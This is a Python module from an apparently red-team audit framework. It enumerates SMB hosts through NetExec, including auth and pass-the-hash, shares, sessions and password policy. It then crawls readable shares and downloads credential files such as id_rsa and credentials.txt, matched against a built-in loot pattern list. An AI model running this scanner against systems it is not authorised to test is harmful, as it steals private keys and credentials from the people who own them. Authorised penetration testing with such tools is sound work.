"""
src/red_audit/scanners/smb.py - Advanced SMB Enumeration & Surgical Exfiltration
Optimized for: Raspberry Pi 5 | 16GB RAM

Architecture:
  NetExec (nxc) — recon layer: auth check, host fingerprint, share list,
                               active sessions, password policy
  pysmb          — exfil layer: BFS file crawl and targeted file download
"""

__version__ = "1.0.0"

import contextlib
import os
import re
import shutil
import subprocess
from collections import deque
from pathlib import Path
from typing import Any

from smb.SMBConnection import SMBConnection

from red_audit.reporting.finding import Finding
from red_audit.utils.logger import log

COMPILED_LOOT_PATTERNS = [
    re.compile(r"id_rsa", re.IGNORECASE),
    re.compile(r"\.config$", re.IGNORECASE),
    re.compile(r"credentials\.txt", re.IGNORECASE),
]

_LINE_PREFIX_RE = re.compile(r"^SMB\s+\S+\s+\d+\s+\S+\s+")
_HOST_INFO_RE   = re.compile(
    r"\(name:(\S+?)\)\s*\(domain:(\S+?)\)\s*\(signing:(True|False)\)\s*\(SMBv1:(True|False)\)",
    re.IGNORECASE,
)
_OS_RE = re.compile(r"\[\*\]\s+(.*?)\s+\(name:")
_NXC_TIMEOUT = 30


def _strip_prefix(line: str) -> str:
    """Strips the 'SMB  IP  PORT  HOSTNAME  ' prefix from an nxc output line."""
    m = _LINE_PREFIX_RE.match(line)
    return line[m.end():].strip() if m else line.strip()


class NetExecRunner:
    """
    Runs nxc smb commands and parses output into Red Audit findings.
    Covers: host fingerprint, auth result, share enum, sessions, password policy.
    """

    def __init__(
        self,
        target: str,
        username: str = "",
        password: str = "",
        domain: str = "",
        ntlm_hash: str = "",
        config: dict[str, Any] | None = None,
    ) -> None:
        self.target     = target
        self.username   = username
        self.password   = password
        self.domain     = domain
        self.ntlm_hash  = ntlm_hash
        self.config     = config or {}

        self.auth_succeeded:    bool       = False
        self.is_admin:          bool       = False
        self.accessible_shares: list[str]  = []

    def is_available(self) -> bool:
        return shutil.which("nxc") is not None

    def _auth_args(self) -> list[str]:
        args = ["-u", self.username or ""]
        if self.ntlm_hash:
            args += ["-H", self.ntlm_hash]
        else:
            args += ["-p", self.password or ""]
        if self.domain:
            args += ["-d", self.domain]
        return args

    def _run(self, extra_args: list[str]) -> str:
        cmd = ["nxc", "smb", self.target] + self._auth_args() + extra_args
        log.debug(f"[*] nxc: {' '.join(cmd)}")
        try:
            result = subprocess.run(
                cmd, capture_output=True, text=True, timeout=_NXC_TIMEOUT,
            )
            return result.stdout + result.stderr
        except subprocess.TimeoutExpired:
            log.warning(f"[!] nxc timed out on {self.target}")
            return ""
        except Exception as e:
            log.error(f"[-] nxc execution error: {e}")
            return ""

    def _parse_host_info(self, output: str) -> dict[str, Any] | None:
        for line in output.splitlines():
            m = _HOST_INFO_RE.search(line)
            if m:
                content  = _strip_prefix(line)
                os_match = _OS_RE.search(content)
                return {
                    "hostname": m.group(1),
                    "domain":   m.group(2),
                    "signing":  m.group(3) == "True",
                    "smb_v1":   m.group(4) == "True",
                    "os":       os_match.group(1).strip() if os_match else "Unknown",
                }
        return None

    def _parse_auth(self, output: str) -> tuple[bool, bool]:
        """Returns (auth_succeeded, is_admin)."""
        for line in output.splitlines():
            content = _strip_prefix(line)
            if content.startswith("[+]") and "Enumerated" not in content:
                return True, "(Pwn3d!)" in line
            if content.startswith("[-]"):
                return False, False
        return False, False

    def _parse_shares(self, output: str) -> list[tuple[str, str]]:
        """
        Returns list of (share_name, permissions). Skips header/separator rows.
        WHY: nxc share tables have three columns (Share, Permissions, Remark).
             Splitting on whitespace conflates Permissions with Remark for shares
             that have a remark but no permissions (e.g. IPC$). Reading column
             offsets from the header row avoids that ambiguity.
        """
        shares: list[tuple[str, str]] = []
        in_table     = False
        perm_col     = 0
        remark_col   = 0
        header_found = False

        for line in output.splitlines():
            content = _strip_prefix(line)

            if "Enumerated shares" in content:
                in_table = True
                continue
            if not in_table:
                continue

            if content.startswith("Share") and "Permissions" in content:
                perm_col     = content.index("Permissions")
                remark_col   = content.index("Remark") if "Remark" in content else len(content)
                header_found = True
                continue

            if content.startswith("-----"):
                continue

            if not content.strip():
                continue

            if header_found and perm_col > 0:
                share_name = content[:perm_col].strip()
                perms      = content[perm_col:remark_col].strip()
            else:
                parts      = re.split(r'\s{2,}', content.strip())
                share_name = parts[0].strip() if parts else ""
                perms      = parts[1].strip() if len(parts) > 1 else ""

            if share_name:
                shares.append((share_name, perms))

        return shares

    def _parse_sessions(self, output: str) -> list[str]:
        """Returns list of active session usernames."""
        sessions: list[str] = []
        in_table = False
        for line in output.splitlines():
            content = _strip_prefix(line)
            if "Enumerated sessions" in content:
                in_table = True
                continue
            if not in_table:
                continue
            parts = re.split(r'\s{2,}', content.strip())
            if parts and parts[0] and not parts[0].startswith(("-", "[")):
                sessions.append(parts[0])
        return sessions

    def _parse_pass_pol(self, output: str) -> dict[str, Any]:
        """Extracts key password policy fields."""
        pol: dict[str, Any] = {}
        for line in output.splitlines():
            content = _strip_prefix(line)
            if "Minimum password length:" in content:
                try:
                    pol["min_length"] = int(content.split(":")[-1].strip())
                except ValueError:
                    pol["min_length"] = None
            elif "Account Lockout Threshold:" in content:
                val = content.split(":")[-1].strip()
                pol["lockout_threshold"] = None if val.lower() == "none" else val
            elif "Domain Password Complex:" in content:
                pol["complexity"] = "Enabled" in content
            elif "Maximum password age:" in content:
                pol["max_age"] = content.split(":", 1)[-1].strip()
        return pol

    def run_all(self) -> list[dict[str, Any]]:
        """
        Single nxc invocation with --shares --sessions --pass-pol.
        Returns all findings; populates auth_succeeded, is_admin, accessible_shares.
        """
        findings: list[dict[str, Any]] = []
        output = self._run(["--shares", "--sessions", "--pass-pol"])
        if not output:
            return findings

        # --- Host fingerprint ---
        host = self._parse_host_info(output)
        if host:
            findings.append({
                "title":          "SMB Host Enumerated",
                "description":    f"NetExec identified {self.target} ({host['hostname']}) running {host['os']}.",
                "severity":       "Info",
                "module":         "smb",
                "category":       "Discovery",
                "affected_object": self.target,
                "evidence": (
                    f"Hostname: {host['hostname']}\n"
                    f"Domain:   {host['domain']}\n"
                    f"OS:       {host['os']}\n"
                    f"Signing:  {host['signing']}\n"
                    f"SMBv1:    {host['smb_v1']}"
                ),
                "mitre_attack_id": "T1046",
                "raw_data": host,
            })

            if host["smb_v1"]:
                findings.append({
                    "title":          "SMBv1 Enabled",
                    "description":    f"{self.target} has SMBv1 enabled — vulnerable to EternalBlue (CVE-2017-0144).",
                    "severity":       "High",
                    "module":         "smb",
                    "category":       "Vulnerability",
                    "affected_object": self.target,
                    "evidence":       f"SMBv1 detected on {host['hostname']} ({host['domain']})",
                    "mitre_attack_id": "T1210",
                    "raw_data":       {"smb_v1": True},
                })

            if not host["signing"]:
                findings.append({
                    "title":          "SMB Signing Disabled",
                    "description":    f"SMB signing is disabled on {self.target} — susceptible to NTLM relay attacks.",
                    "severity":       "Medium",
                    "module":         "smb",
                    "category":       "Vulnerability",
                    "affected_object": self.target,
                    "evidence":       f"signing=False on {host['hostname']}",
                    "mitre_attack_id": "T1557",
                    "raw_data":       {"signing": False},
                })

        # --- Auth result ---
        self.auth_succeeded, self.is_admin = self._parse_auth(output)

        if self.is_admin:
            findings.append({
                "title":          "SMB Admin Access (Pwn3d!)",
                "description":    f"{self.username}@{self.target} has local admin rights.",
                "severity":       "Critical",
                "module":         "smb",
                "category":       "Credential Access",
                "affected_object": self.target,
                "evidence":       f"nxc confirmed (Pwn3d!) for {self.username}",
                "mitre_attack_id": "T1078",
                "raw_data":       {"username": self.username, "admin": True},
            })
        elif self.auth_succeeded:
            findings.append({
                "title":          "SMB Authentication Successful",
                "description":    f"Credentials valid for {self.username} on {self.target}.",
                "severity":       "Low",
                "module":         "smb",
                "category":       "Credential Access",
                "affected_object": self.target,
                "evidence":       f"Auth succeeded: {self.username}@{self.target}",
                "mitre_attack_id": "T1078",
                "raw_data":       {"username": self.username, "admin": False},
            })

        if not self.auth_succeeded:
            log.info(f"[-] nxc: auth failed for {self.username}@{self.target}")
            return findings

        # --- Share enumeration ---
        for share_name, perms in self._parse_shares(output):
            if share_name == "IPC$":
                continue

            is_admin_share = share_name in ("ADMIN$", "C$")
            has_read       = "READ" in perms.upper()

            if has_read:
                self.accessible_shares.append(share_name)

            if not perms:
                continue

            severity = "High" if is_admin_share and has_read else "Low" if has_read else "Info"
            findings.append({
                "title":          f"SMB Share Accessible: {share_name}",
                "description":    f"Share '{share_name}' on {self.target} is accessible ({perms}).",
                "severity":       severity,
                "module":         "smb",
                "category":       "Discovery",
                "affected_object": f"{self.target}\\{share_name}",
                "evidence":       f"Share: {share_name}\nPermissions: {perms}",
                "mitre_attack_id": "T1135",
                "raw_data":       {"share": share_name, "permissions": perms},
            })

        # --- Active sessions ---
        sessions = self._parse_sessions(output)
        if sessions:
            findings.append({
                "title":          "Active SMB Sessions Detected",
                "description":    f"{len(sessions)} active session(s) found on {self.target}.",
                "severity":       "Medium",
                "module":         "smb",
                "category":       "Discovery",
                "affected_object": self.target,
                "evidence":       "Active users:\n" + "\n".join(sessions),
                "mitre_attack_id": "T1049",
                "raw_data":       {"sessions": sessions},
            })

        # --- Password policy ---
        pol = self._parse_pass_pol(output)
        if pol:
            pol_summary = "\n".join(f"{k}: {v}" for k, v in pol.items())

            if pol.get("min_length") is not None and pol["min_length"] < 8:
                findings.append({
                    "title":          "Weak Password Policy: Short Minimum Length",
                    "description":    f"Minimum password length is {pol['min_length']} on {self.target}.",
                    "severity":       "High",
                    "module":         "smb",
                    "category":       "Vulnerability",
                    "affected_object": self.target,
                    "evidence":       pol_summary,
                    "mitre_attack_id": "T1110",
                    "raw_data":       pol,
                })

            if pol.get("lockout_threshold") is None:
                findings.append({
                    "title":          "Account Lockout Disabled",
                    "description":    f"No lockout policy on {self.target} — brute force is unrestricted.",
                    "severity":       "High",
                    "module":         "smb",
                    "category":       "Vulnerability",
                    "affected_object": self.target,
                    "evidence":       pol_summary,
                    "mitre_attack_id": "T1110",
                    "raw_data":       pol,
                })

            if pol.get("complexity") is False:
                findings.append({
                    "title":          "Password Complexity Disabled",
                    "description":    f"Password complexity requirements are off on {self.target}.",
                    "severity":       "Medium",
                    "module":         "smb",
                    "category":       "Vulnerability",
                    "affected_object": self.target,
                    "evidence":       pol_summary,
                    "mitre_attack_id": "T1110",
                    "raw_data":       pol,
                })

        return findings


class SMBScanner:
    """
    Stateless worker module for SMB enumeration & exfiltration.
    NetExec handles recon; pysmb handles targeted file download.
    """

    def __init__(
        self, target: str, username: str = '', password: str = '',
        domain: str = '', ntlm_hash: str = '', config: dict[str, Any] | None = None,
    ) -> None:
        self.target    = target
        self.username  = username
        self.password  = password
        self.domain    = domain
        self.ntlm_hash = ntlm_hash
        self.config    = config or {}
        self.max_depth = self.config.get("max_depth", 4)
        self.loot_dir  = Path(self.config.get("loot_directory", "./loot"))
        self.conn: SMBConnection | None = None

    def run(self, config: dict[str, Any], dynamic_data: str | dict[str, Any]) -> list[dict[str, Any]]:
        """
        Main entry point.
        Step 1 — NetExec recon (if available).
        Step 2 — pysmb file crawl on shares confirmed readable by nxc.
        Falls back to pysmb-only if nxc is not installed.
        """
        all_findings: list[dict[str, Any]] = []

        target   = dynamic_data if isinstance(dynamic_data, str) else ""
        username = config.get("username", "")
        password = config.get("password", "")
        domain   = config.get("domain", "")
        hash_val = config.get("hash", "")
        max_depth = config.get("max_depth", self.max_depth)

        self.target    = target
        self.username  = username
        self.password  = password
        self.domain    = domain
        self.ntlm_hash = hash_val

        if not target:
            log.warning("[!] No target provided for SMB scan. Skipping.")
            return all_findings

        nxc = NetExecRunner(
            target=target, username=username, password=password,
            domain=domain, ntlm_hash=hash_val, config=config,
        )

        if nxc.is_available():
            log.info(f"[*] NetExec SMB recon on {target}...")
            all_findings.extend(nxc.run_all())

            if nxc.auth_succeeded and nxc.accessible_shares:
                log.info(f"[*] Auth confirmed — crawling {len(nxc.accessible_shares)} share(s) via pysmb...")
                if self.connect():
                    for share in nxc.accessible_shares:
                        if share in ("IPC$", "ADMIN$"):
                            continue
                        all_findings.extend(self._smart_crawl(share, max_depth=max_depth))
                    if self.conn:
                        with contextlib.suppress(Exception):
                            self.conn.logoff()
            elif not nxc.auth_succeeded:
                log.info(f"[-] nxc auth failed for {target}. Skipping file crawl.")

        else:
            log.warning("[!] nxc not in PATH — pysmb-only fallback active.")
            try:
                if not self.connect():
                    log.error("[-] pysmb: connection failed. Aborting.")
                    return []
                assert self.conn is not None
                for share in self.conn.listShares():
                    share_name = share.name.rstrip('\x00')
                    if share_name in ('IPC$', 'ADMIN$'):
                        continue
                    log.info(f"[*] pysmb crawl: {share_name}")
                    all_findings.extend(self._smart_crawl(share_name, max_depth=max_depth))
            except Exception as e:
                log.error(f"[-] pysmb fallback error: {e}")
            finally:
                if self.conn:
                    with contextlib.suppress(Exception):
                        self.conn.logoff()

        return all_findings

    def connect(self) -> bool:
        """Establishes pysmb connection for file exfiltration."""
        try:
            log.info(f"[*] pysmb connecting to {self.target}...")
            password = self.ntlm_hash if self.ntlm_hash else self.password
            self.conn = SMBConnection(
                self.username, password, "red-audit",
                self.config.get("server_name", "") or self.target,
                domain=self.domain, use_ntlm_v2=True, is_direct_tcp=True,
            )
            connected = self.conn.connect(self.target, 445, timeout=float(self.config.get("out", 5.0)))
            if not connected:
                log.error(f"[-] pysmb connect() returned False for {self.target}")
                self.conn = None
                return False
            log.info(f"[+] pysmb connected as {self.username or 'Guest'}")
            return True
        except Exception as e:
            log.error(f"[-] pysmb connection failed: {e}")
            self.conn = None
            return False

    def _is_loot(self, filename: str) -> bool:
        return any(p.search(filename) for p in COMPILED_LOOT_PATTERNS)

    def _smart_crawl(self, share_name: str, max_depth: int) -> list[Finding]:
        """BFS crawler for sensitive file discovery and exfiltration."""
        findings: list[Finding] = []
        queue: deque             = deque([("", 0)])
        seen_paths: set[str]     = {f"\\\\{self.target}\\{share_name}"}

        if self.conn is None:
            raise RuntimeError("SMB connection must be established before crawling.")

        log.info(f"[*] Crawling: \\\\{self.target}\\{share_name}")

        while queue:
            curr_path, depth = queue.popleft()
            if depth > max_depth:
                continue
            try:
                entries = self.conn.listPath(share_name, curr_path or "/")
                for entry in entries:
                    name = entry.filename
                    if name in ('.', '..'):
                        continue
                    full_path = (curr_path + "/" + name).lstrip("/")
                    if entry.isDirectory:
                        if full_path not in seen_paths:
                            seen_paths.add(full_path)
                            queue.append((full_path, depth + 1))
                        continue
                    if self._is_loot(name):
                        log.warning(f"[!] Loot: {full_path}")
                        self._exfiltrate_file(share_name, full_path, name)
                        findings.append(Finding(
                            title="Sensitive File Discovered via SMB",
                            description=f"High-value file '{name}' found in share {share_name}",
                            severity="Critical" if "id_rsa" in name.lower() else "High",
                            module="smb",
                            category="exfiltration",
                            affected_object=f"{self.target}\\{share_name}\\{full_path}",
                            evidence=f"Filename: {name}",
                            remediation="Restrict SMB share permissions and audit user access.",
                            mitre_attack_id="T1083",
                            raw_data={"path": full_path, "share": share_name, "size": entry.file_size},
                        ))
            except Exception as e:
                if any(m in str(e) for m in ("Unable to connect", "Access denied", "Path not found")):
                    log.debug(f"[-] No access to {share_name}: {e}")
                else:
                    log.debug(f"[-] Error in {curr_path} on {share_name}: {e}")
                continue

        return findings

    def _exfiltrate_file(self, share_name: str, remote_path: str, filename: str) -> None:
        local_loot_path = self.loot_dir / f"{self.target}_{share_name}_{filename}"
        if self.conn is None:
            return
        try:
            log.info(f"[*] Exfiltrating {filename} → {local_loot_path}")
            self.loot_dir.mkdir(parents=True, exist_ok=True)
            with open(local_loot_path, "wb") as f:
                self.conn.retrieveFile(share_name, remote_path, f)
            os.chmod(local_loot_path, 0o644)
            log.info(f"[+] Saved: {local_loot_path}")
        except Exception as e:
            log.error(f"[-] Exfiltration failed for {filename}: {e}")


def create_smb_scanner(
    target: str, username: str = '', password: str = '',
    domain: str = '', ntlm_hash: str = '', config: dict[str, Any] | None = None,
) -> SMBScanner:
    return SMBScanner(
        target=target, username=username, password=password,
        domain=domain, ntlm_hash=ntlm_hash, config=config or {},
    )
